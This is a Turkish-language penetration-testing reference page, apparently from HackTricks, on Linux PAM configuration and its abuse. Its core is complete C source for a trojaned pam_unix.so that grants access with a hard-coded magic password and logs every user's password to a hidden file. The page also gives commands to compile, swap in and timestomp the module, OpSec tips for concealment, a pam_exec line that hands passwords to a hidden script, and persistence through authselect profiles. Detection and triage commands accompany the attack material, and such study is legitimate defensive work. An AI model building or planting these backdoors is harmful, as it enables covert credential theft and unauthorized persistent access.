# <span class="translation-source-anchor" id="pam---pluggable-authentication-modules"></span>PAM - Takılabilir Kimlik Doğrulama Modülleri

{{#include ../../banners/hacktricks-training.md}}

### <span class="translation-source-anchor" id="basic-information"></span>Temel Bilgiler

**PAM (Takılabilir Kimlik Doğrulama Modülleri)** , bilgisayar hizmetlerine erişmeye çalışan kullanıcıların kimliğini **doğrulayan** ve erişimlerini çeşitli ölçütlere göre denetleyen bir güvenlik mekanizmasıdır. Dijital bir kapı görevlisi gibidir; yalnızca yetkili kullanıcıların belirli hizmetleri kullanabilmesini sağlar ve sistemin aşırı yüklenmesini önlemek için kullanımlarını kısıtlayabilir.

#### <span class="translation-source-anchor" id="configuration-files"></span>Yapılandırma Dosyaları

- **Solaris** , eski merkezi dosya olan `/etc/pam.conf` dosyasını destekler; ancak güncel öneriler, `/etc/pam.d` altındaki hizmet dosyalarının kullanılmasını tercih eder.<sup>[[10]](#references)</sup>
- **Linux sistemleri** dizin yaklaşımını tercih eder ve hizmete özgü yapılandırmaları `/etc/pam.d` içinde saklar. Örneğin, oturum açma hizmetinin yapılandırma dosyası `/etc/pam.d/login` konumundadır.<sup>[[1]](#references)</sup>

Oturum açma hizmeti için bir PAM yapılandırması şu şekilde görünebilir:

```
auth required /lib/security/pam_securetty.so
auth required /lib/security/pam_nologin.so
auth sufficient /lib/security/pam_ldap.so
auth required /lib/security/pam_unix_auth.so try_first_pass
account sufficient /lib/security/pam_ldap.so
account required /lib/security/pam_unix_acct.so
password required /lib/security/pam_cracklib.so
password required /lib/security/pam_ldap.so
password required /lib/security/pam_pwdb.so use_first_pass
session required /lib/security/pam_unix_session.so
```

#### <span class="translation-source-anchor" id="pam-management-realms"></span>**PAM Yönetim Alanları**

Yönetim grupları olarak da adlandırılan bu alanlar **auth**, **account**, **password** ve **session** öğelerini içerir. Her biri kimlik doğrulama ve oturum yönetimi sürecinin farklı yönlerinden sorumludur:<sup>[[1]](#references)</sup>

- **Auth**: Kullanıcı kimliğini doğrular; genellikle parola ister.
- **Account**: Grup üyeliği veya günün saatine bağlı kısıtlamalar gibi koşulları denetleyerek hesabı doğrular.
- **Password**: Karmaşıklık denetimleri veya sözlük saldırılarını önleme dâhil parola güncellemelerini yönetir.
- **Session**: Dizinleri bağlama veya kaynak sınırlarını ayarlama gibi, bir hizmet oturumu başlarken ya da sona ererken gerçekleştirilen işlemleri yönetir.

#### <span class="translation-source-anchor" id="pam-module-controls"></span>**PAM Modül Denetimleri**

Denetimler, modülün başarıya veya başarısızlığa nasıl tepki vereceğini belirleyerek genel kimlik doğrulama sürecini etkiler. Bunlar şunlardır:<sup>[[1]](#references)</sup>

- **Required**: Zorunlu bir modülün başarısız olması sonunda işlemin başarısız olmasına yol açar; ancak bundan önce sonraki tüm modüller denetlenir.
- **Requisite**: Başarısızlık durumunda işlem derhâl sonlandırılır.
- **Sufficient**: Daha önceki hiçbir `required` modül başarısız olmadıysa başarı hemen döndürülür ve aynı yönetim grubundaki kalan modüller atlanır.
- **Optional**: Yalnızca yığındaki tek modül olması durumunda başarısızlığa neden olur.

#### <span class="translation-source-anchor" id="offensive-semantics-that-matter"></span>Önem Taşıyan Saldırgan Kullanım Anlamları

PAM'i incelerken veya değiştirirken, **eklenen bir kuralın konumu** , kuralı hangi yığının göreceğini belirler:<sup>[[1]](#references)[[13]](#references)</sup>

- `include` ve `substack` diğer dosyalardaki kuralları içeri alır. Bu nedenle `sshd` dosyasını düzenlemek yalnızca SSH'yi etkileyebilirken `system-auth`, `common-auth` veya başka bir paylaşılan yığını düzenlemek aynı anda birden fazla hizmeti etkiler.<sup>[[1]](#references)[[13]](#references)</sup>
- PAM, `[success=1 default=ignore]` gibi köşeli parantezli denetimleri de destekler. Bunlar, `pam_unix.so` modülünü açıkça değiştirmek yerine, özel bir denetim başarılı olduktan sonra **bir veya daha fazla modülü atlamak** için kötüye kullanılabilir.<sup>[[1]](#references)</sup>
- `module-path`, **mutlak** (`/usr/lib/security/pam_custom.so`) olabilir veya varsayılan PAM modül dizinine göre **göreli** olabilir. Modern Linux sistemlerinde gerçek dizinler genellikle `/lib/security`, `/lib64/security`, `/usr/lib/security` ya da `/usr/lib/x86_64-linux-gnu/security` gibi çoklu mimari yollarıdır.<sup>[[1]](#references)[[14]](#references)</sup>

Operatörler için kısa not: Düzeltme yapmadan önce her zaman **tam hizmet grafiğini** çıkarın. Örneğin, bazı dağıtımlarda `sshd -> password-auth -> system-auth`, diğerlerinde `sshd -> system-remote-login -> system-login -> system-auth` kullanılması, aynı tek satırlık implantın amaçlanandan çok daha geniş bir alana yayılabileceği anlamına gelir.<sup>[[1]](#references)[[13]](#references)</sup>

Özel bir `auth` modülü, hesap parolasından sonra `sudo` için etkileşimli bir doğrulama ekleyebilir. Doğrulama adımını elle incelemeden önce geçerli `/etc/pam.d/sudo` yığınını, dahil edilen ilkeleri, modül bağımsız değişkenlerini ve başvurulan yerel veri dosyalarının izinlerini inceleyin. Yalnızca okunabilir bir doğrulama sözcük listesi, parola denetimini atlatmaz veya sudoers yetkisi oluşturmaz. Ayrıcalıklı bir geçiş için hesap kimlik doğrulamasının doğru yapılması, gerekli tüm PAM adımlarının tamamlanması ve root yetkisi verebilen bir sudo kuralı gerekir; gözetimsiz numaralandırma doğrulama adımını tetiklememelidir.

Eski Ubuntu [`pam_motd` sahiplik açığında (CVE-2010-0832)](https://ubuntu.com/security/cve-2010-0832), gerçek `libpam-modules` derlemesini ve bir oturum açma hizmetinin etkilenen oturum modülünü çağırıp çağırmadığını inceleyin. Ubuntu, açığı 9.10 için **1.1.0-2ubuntu1.1** ve 10.04 LTS için **1.1.1-2ubuntu5** sürümlerinde düzeltti; diğer sürümler veya satıcıların geriye taşıdığı düzeltmeler için ayrı paket değerlendirmesi gerekir. Bildirilen yol, kullanıcının kendi `.cache` dizinini bir sembolik bağla değiştirmesini ve ardından PAM üzerinden oturum açmayı tetiklemesini gerektiriyordu; bu da eski modülün korunan bir hedefin sahipliğini değiştirmesine yol açıyordu. Tek başına bir `.cache` girdisi, `pam_motd.so` satırı veya eski çekirdek sürümü açığa maruz kalındığını göstermez; dosyaları değiştirmeden veya pasif numaralandırma sırasında oturum açmayı başlatmadan, ana dizin üzerindeki denetimi, etkin modül sürümünü, oturum açılabilirliğini, sembolik bağların işlenişini, ve hedef izinlerini kontrol edin. [Ubuntu'nun güvenlik duyurusuna](https://ubuntu.com/security/notices/USN-959-1) bakın.

#### <span class="translation-source-anchor" id="example-scenario"></span>Örnek senaryo

Birden çok kimlik doğrulama modülünün bulunduğu bir kurulumda süreç, katı bir sırayla ilerler. `pam_securetty` modülü oturum açma terminalini yetkisiz bulursa root oturumları engellenir; ancak modülün "required" durumu nedeniyle tüm modüller yine de işlenir. `pam_env`, ortam değişkenlerini ayarlayarak kullanıcı deneyimini iyileştirebilir. `pam_ldap` ve `pam_unix` modülleri, kullanıcının kimliğini doğrulamak için birlikte çalışır; `pam_unix` daha önce sağlanmış bir parolayı kullanmaya çalışarak kimlik doğrulama yöntemlerinin verimliliğini ve esnekliğini artırır.<sup>[[1]](#references)[[13]](#references)[[15]](#references)[[16]](#references)[[17]](#references)</sup>


## <span class="translation-source-anchor" id="pam_permit-in-a-service-stack"></span>Hizmet yığınında `pam_permit`

`pam_permit.so`, PAM denetimlerinde başarı döndürür. Daha düşük ayrıcalıklı bir kullanıcı bir hizmetin etkin PAM ilkesini değiştirebiliyorsa, bu modülün kimlik doğrulama yığınını kısa devre yapan bir denetim bayrağıyla eklenmesi, o hizmet için parola denetimini kaldırabilir. `sudo` için hangi hizmetlerin etkilendiğine karar vermeden önce `/etc/pam.d/sudo` dosyasını ve dahil edilen `common-auth` veya `system-auth` dosyalarını inceleyin. PAM kimlik doğrulamasının atlatılması, yeni bir sudoers kuralı **vermez** ; kullanıcının istenen komutu çalıştırma yetkisi yine de olmalıdır. Tek bir `sufficient pam_permit.so` satırının her zaman başarılı olacağını varsaymak yerine kural sırasını ve daha önceki `required` hatalarını kontrol edin.

## <span class="translation-source-anchor" id="backdooring-pam--hooking-pam_unixso"></span>PAM’i arka kapıyla ele geçirme – `pam_unix.so` kancasını kullanma

Yüksek değerli Linux ortamlarında klasik bir kalıcılık hilesi, **meşru PAM kitaplığını truva atı yerleştirilmiş bir yedek modülle değiştirmektir**. PAM yığınında `pam_unix.so` yüklenen bir ana makinede SSH veya konsol kimlik doğrulaması, bu modülün `pam_sm_authenticate()` giriş noktasını çağırabilir; kötü amaçlı bir yedek, kimlik bilgilerini ele geçirebilir veya *gizli* bir parola atlatma mekanizması uygulayabilir.<sup>[[2]](#references)[[11]](#references)</sup>

### <span class="translation-source-anchor" id="compilation-cheatsheet"></span>Derleme Kısa Rehberi
Aşağıdaki taslakta, Linux-PAM’in `pam_sm_authenticate()` hizmet giriş noktası ve kimlik doğrulama belirtecine erişmek için `pam_get_authtok()` kullanılır.<sup>[[11]](#references)[[12]](#references)</sup>
<details>
<summary>Örnek `pam_unix.so` truva atı</summary>

```c
#define _GNU_SOURCE
#include <security/pam_modules.h>
#include <security/pam_ext.h>
#include <dlfcn.h>
#include <stdio.h>
#include <fcntl.h>
#include <string.h>
#include <unistd.h>

static void *real_module;
static int (*orig_auth)(pam_handle_t *, int, int, const char **);
static int (*orig_setcred)(pam_handle_t *, int, int, const char **);
static const char *MAGIC = "Sup3rS3cret!";

static int load_original(void) {
    if (real_module) return 0;
    real_module = dlopen("/lib/security/pam_unix.so.bak", RTLD_NOW | RTLD_LOCAL);
    if (!real_module) return -1;
    orig_auth = dlsym(real_module, "pam_sm_authenticate");
    orig_setcred = dlsym(real_module, "pam_sm_setcred");
    return (orig_auth && orig_setcred) ? 0 : -1;
}

PAM_EXTERN int pam_sm_authenticate(pam_handle_t *pamh, int flags, int argc, const char **argv) {
    const char *user = NULL, *pass = NULL;
    pam_get_user(pamh, &user, NULL);
    pam_get_authtok(pamh, PAM_AUTHTOK, &pass, NULL);

    /* Magic pwd → immediate success */
    if(pass && strcmp(pass, MAGIC) == 0) return PAM_SUCCESS;

    /* Credential harvesting */
    if (user && pass) {
        int fd = open("/usr/bin/.dbus.log", O_WRONLY|O_APPEND|O_CREAT, 0600);
        if (fd >= 0) {
            dprintf(fd, "%s:%s\n", user, pass);
            close(fd);
        }
    }

    /* Forward to the renamed original module. */
    if (load_original() != 0) return PAM_SYSTEM_ERR;
    return orig_auth(pamh, flags, argc, argv);
}

PAM_EXTERN int pam_sm_setcred(pam_handle_t *pamh, int flags, int argc, const char **argv) {
    if (load_original() != 0) return PAM_SYSTEM_ERR;
    return orig_setcred(pamh, flags, argc, argv);
}
```

</details>

Derleyip gizlice değiştirin (yedekleme/zaman damgasını değiştirme yöntemi Unit 42 tarafından belgelenmiştir). Sarmalayıcıdaki sabit kodlanmış yedekleme yolunu ve aşağıdaki komutları hedefin gerçek PAM modül dizinine göre ayarlayın:<sup>[[2]](#references)</sup>
```bash
gcc -fPIC -shared -o pam_unix.so trojan_pam.c -ldl -lpam
mv /lib/security/pam_unix.so /lib/security/pam_unix.so.bak
mv pam_unix.so /lib/security/pam_unix.so
chmod 644 /lib/security/pam_unix.so     # keep original perms
touch -r /bin/ls /lib/security/pam_unix.so  # timestomp
```

### <span class="translation-source-anchor" id="opsec-tips"></span>OpSec İpuçları
1. **Atomik üzerine yazma** – kısmen yazılmış bir kimlik doğrulama modülü bırakmamak için kitaplığın tamamını geçici bir dosyaya yazın ve ardından dosyayı hedef konuma yeniden adlandırın.
2. Unit 42’nin AuthDoor analizinde `/usr/bin/.dbus.log` gibi bir yol gözlemlendi; bu nedenle bu yol, araştırmalarda kullanılabilecek yararlı bir göstergedir.<sup>[[2]](#references)</sup>
3. Diğer yönetim işlemlerinin çalışmaya devam etmesi için PAM yığınının beklediği giriş noktalarını (örneğin `pam_sm_authenticate` ve `pam_sm_setcred`) koruyun.<sup>[[11]](#references)[[18]](#references)</sup>

### <span class="translation-source-anchor" id="detection"></span>Tespit
Paket bütünlüğü kontrollerinde RPM, kurulu dosyaların meta verilerini doğrular; `debsums -s` sağlama toplamı hatalarını bildirir ve inceleme bölümündeki `dpkg -S` paket sahipliğini sorgular; denetim izleme sözdizimi, bir yola yapılan yazma işlemlerini ve öznitelik değişikliklerini kaydeder.<sup>[[6]](#references)[[7]](#references)[[8]](#references)[[9]](#references)</sup>
* `pam_unix.so` dosyasının MD5/SHA256 değerlerini dağıtım paketindekilerle karşılaştırın.
* Elle karma hesaplamadan değiştirilmiş kitaplıkları tespit etmek için `rpm -V pam` veya `debsums -s libpam-modules` kullanın.
* `/lib/security/` altında herkesin yazabildiği veya sahipliği olağandışı olan dosyaları kontrol edin.
* `auditd` kuralı: `-w /lib/security/pam_unix.so -p wa -k pam-backdoor`.
* Beklenmeyen modüller için PAM yapılandırmalarını grep ile tarayın: `grep -R "pam_[a-z].*\.so" /etc/pam.d/ | grep -v pam_unix`.

Bu `pam_` grep’i, başka `.so` temel adlarına sahip özel modülleri gözden kaçırır. `/etc/pam.d` içindeki (ve kullanılıyorsa `/etc/pam.conf` dosyasındaki) **etkin** `auth`, `account`, `password` ve `session` satırlarını; denetim bayrakları ve dahil edilen yığınlar da dahil olmak üzere inceleyin. Normal parola denetiminden önce `auth sufficient` olarak yerleştirilmiş tanımadığınız bir modül, paket sahipliğinin ve ikili dosyanın incelenmesini gerektirir; [PAM’in denetim sözdizimi](https://man7.org/linux/man-pages/man5/pam.d.5.html), başarılı bir işlemin yığının o bölümünü erkenden sonlandırmasını sağlayabilir. Bir modül adı, olağandışı zaman damgası veya `nodelay` seçeneği tek başına bir atlatmayı kanıtlamaz. Davranış zamanlama sızıntısına işaret ediyorsa önce uygulamayı ve hizmete erişilebilirliği inceleyin; rutin tarama, kimlik doğrulama tahminlerini tekrar tekrar göndermemelidir.

### <span class="translation-source-anchor" id="quick-triage-commands-post-compromise-or-threat-hunting"></span>Hızlı triyaj komutları (sisteme sızma sonrası veya tehdit avı)
```bash
# 1) Spot alien PAM objects
find /{lib,usr/lib,usr/local/lib}{,64}/security -type f -printf '%p %s %M %u:%g %TY-%Tm-%Td\n' | grep -E 'pam_|libselinux'

# 2) Verify package integrity
command -v rpm >/dev/null && rpm -V pam || debsums -s libpam-modules

# 3) Identify non-packaged PAM modules
for f in /{lib,usr/lib,usr/local/lib}{,64}/security/*.so; do
    dpkg -S "$f" >/dev/null 2>&1 || echo "UNPACKAGED: $f";
done

# 4) Look for stealth config edits
grep -R "pam_.*\.so" /etc/pam.d/ | grep -E 'plg|selinux|custom|exec'
```

### <span class="translation-source-anchor" id="abusing-pam_exec-for-persistence"></span>Kalıcı erişim için `pam_exec`'in kötüye kullanılması
`pam_unix.so`'yu değiştirmek yerine, `/etc/pam.d/sshd` dosyasına bir `pam_exec` satırı eklemek daha az müdahaleci bir yöntemdir; böylece ilgili PAM satırına ulaşan bir çağrı, normal yığını bozmadan bir yardımcı programı çalıştırır.<sup>[[4]](#references)</sup>
```bash
# Run during the auth phase; expose_authtok sends the token on stdin
auth optional pam_exec.so quiet expose_authtok /usr/local/bin/.ssh_hook.sh
```
`pam_exec`, `PAM_USER`, `PAM_RHOST`, `PAM_SERVICE`, `PAM_TTY` ve `PAM_TYPE` gibi ortam değişkenlerinde PAM meta verilerini alır. `expose_authtok` kullanıldığında yardımcı program, `auth` veya `password` aşamalarında parolanın en fazla `PAM_MAX_RESP_SIZE` baytını `stdin` üzerinden okuyabilir. Yardımcı programın gerçek UID yerine etkin UID ile çalışmasını istiyorsanız `seteuid` ekleyin.<sup>[[4]](#references)</sup>

Pratik notlar, `pam_exec` için belgelenen modül türlerini ve `type=` filtresini izler:<sup>[[4]](#references)</sup>

- `session optional pam_exec.so ...`, soketleri yeniden açmak veya ayrık bir arka plan süreci başlatmak gibi **oturum açma sonrası işlemler** için daha uygundur.
- `auth optional pam_exec.so quiet expose_authtok ...`, oturum açılmadan önce çalıştığından **kimlik bilgilerini yakalama** için yaygın tercihtir.
- `type=session` veya `type=auth`, çalıştırmayı belirli bir PAM aşamasıyla sınırlandırmak ve gereksiz yinelenen çalıştırmaları önlemek için kullanılabilir.

Ayrıcalık incelemesinde, geçerli kullanıcının yazabildiği mutlak bir `pam_exec.so` yardımcı programı yolu, dosya yalnızca eklemeye izin verecek şekilde işaretlenmiş (`a`) olsa bile incelemeye değerdir: [bu öznitelik dosyaya ekleme yapılmasına izin verir](https://man7.org/linux/man-pages/man1/chattr.1.html), bu da bir kabuk betiğinin sonraki davranışını değiştirmek için yeterli olabilir. Önce PAM hizmetinin ve olayın gerçekten bu satıra ulaştığını, yardımcı programın ve üst dizinlerinin güvenilir olduğunu ve komutun daha ayrıcalıklı bir kimlikle çalıştığını doğrulayın; [`seteuid` hangi PAM UID'sinin kullanılacağını değiştirir](https://man7.org/linux/man-pages/man8/pam_exec.8.html). Tek başına yazılabilir bir dosya veya `lsattr` sonucu, ayrıcalıklı çalıştırmayı kanıtlamaz.

### <span class="translation-source-anchor" id="surviving-distro-tooling-authselect"></span>Dağıtım araçlarına rağmen kalıcılık: `authselect`

`authselect` kullanan RHEL ve Fedora ailesi sistemlerde, `/etc/pam.d/system-auth` veya `/etc/pam.d/password-auth` gibi oluşturulmuş dosyalarda doğrudan yapılan değişikliklerin üzerine **`authselect` tarafından yazılabilir**. Kalıcılık sağlamak için operatörler çoğu zaman `/etc/authselect/custom/<profile>/` altındaki etkin özel profili değiştirip yeniden seçer.<sup>[[5]](#references)[[19]](#references)</sup>

Root erişiminiz varsa tipik iş akışı:<sup>[[5]](#references)</sup>

```bash
# Inspect the active profile first
authselect current

# If a custom profile already exists, edit its PAM templates instead of system-auth directly
find /etc/authselect/custom -maxdepth 2 -type f \( -name 'system-auth' -o -name 'password-auth' \) -ls

# Regenerate the PAM files after modifying the active custom profile
authselect apply-changes
```

Bu hem saldırı hem de triyaj açısından önemlidir: `/etc/pam.d/system-auth` dosyasında `Generated by authselect` ve `Do not modify this file manually` başlıkları varsa, gerçek kalıcılık noktası `/etc/pam.d/` yerine `/etc/authselect/custom/` altında olabilir.<sup>[[5]](#references)</sup>

### <span class="translation-source-anchor" id="recent-tradecraft-seen-in-the-wild"></span>Sahada görülen güncel saldırı yöntemleri

2025'te **Plague** Linux arka kapısına ilişkin yayımlanan güncel raporlar, aynı temel fikrin daha ileri götürüldüğünü gösterdi: **sabit bir atlatma parolası** içeren kötü amaçlı bir PAM bileşeni, oturum açtıktan sonra oturum izlerini azaltmak için SSH ile ilişkili ortam değişkenlerinin ve kabuk geçmişinin (`HISTFILE=/dev/null`) temizlenmesiyle birlikte kullanılıyordu.<sup>[[3]](#references)</sup> Bu, avcılık için yararlı bir örüntüdür; çünkü arka kapı mantığı PAM'de bulunabilirken gizlenme izleri yalnızca kimlik doğrulama başarılı olduktan **sonra** ortaya çıkabilir.


## <span class="translation-source-anchor" id="references"></span>Kaynaklar

- [1] [pam.conf(5) / pam.d(5) - Linux-PAM Kılavuzu](https://man7.org/linux/man-pages/man5/pam.d.5.html)
- [2] [Gizli Operatörün El Kitabı: Küresel Telekomünikasyon Ağlarına Sızma - Unit 42](https://unit42.paloaltonetworks.com/infiltration-of-global-telecom-networks/)
- [3] [Nextron Systems - Plague: Linux için Yeni Keşfedilen PAM Tabanlı Bir Arka Kapı](https://www.nextron-systems.com/2025/08/01/plague-a-newly-discovered-pam-based-backdoor-for-linux/)
- [4] [pam_exec(8) - Linux-PAM Kılavuzu](https://man7.org/linux/man-pages/man8/pam_exec.8.html)
- [5] [authselect kullanarak kullanıcı kimlik doğrulamasını yapılandırma - Red Hat Enterprise Linux](https://docs.redhat.com/en/documentation/red_hat_enterprise_linux/10/html/configuring_authentication_and_authorization_in_rhel/configuring-user-authentication-using-authselect)
- [6] [rpm(8) - RPM](https://rpm.org/docs/4.20.x/man/rpm.8)
- [7] [debsums(1) - Debian Man Sayfaları](https://manpages.debian.org/unstable/debsums/debsums.1.en.html)
- [8] [auditctl(8) - Linux kılavuz sayfası](https://man7.org/linux/man-pages/man8/auditctl.8.html)
- [9] [dpkg-query(1) - Debian Man Sayfaları](https://manpages.debian.org/testing/dpkg/dpkg-query.1.en.html)
- [10] [Oracle Solaris 11.4'te Kimlik Doğrulamayı Yönetme](https://docs.oracle.com/cd/E37838_01/pdf/E67470.pdf)
- [11] [pam_sm_authenticate(3) - Linux-PAM Kılavuzu](https://man7.org/linux/man-pages/man3/pam_sm_authenticate.3.html)
- [12] [pam_get_authtok(3) - Linux-PAM Kılavuzu](https://man7.org/linux/man-pages/man3/pam_get_authtok.3.html)
- [13] [Sistem Düzeyinde Kimlik Doğrulama Kılavuzu - Red Hat Enterprise Linux 7](https://docs.redhat.com/en/documentation/red_hat_enterprise_linux/7/html-single/system-level_authentication_guide/index)
- [14] [Ubuntu paket dosya listesi: libpam-modules/noble/amd64](https://packages.ubuntu.com/noble/amd64/libpam-modules/filelist)
- [15] [pam_env(8) - Linux-PAM Kılavuzu](https://man7.org/linux/man-pages/man8/pam_env.8.html)
- [16] [pam_unix(8) - Linux-PAM Kılavuzu](https://man7.org/linux/man-pages/man8/pam_unix.8.html)
- [17] [pam_ldap(5) - Debian Man Sayfaları](https://manpages.debian.org/testing/libpam-ldap/pam_ldap.5.en.html)
- [18] [pam_sm_setcred(3) - Linux-PAM Kılavuzu](https://man7.org/linux/man-pages/man3/pam_sm_setcred.3.html)
- [19] [Değişiklikler/Authselect'i Zorunlu Hale Getirme - Fedora Projesi Wiki](https://fedoraproject.org/wiki/Changes/Make_Authselect_Mandatory)

{{#include ../../banners/hacktricks-training.md}}
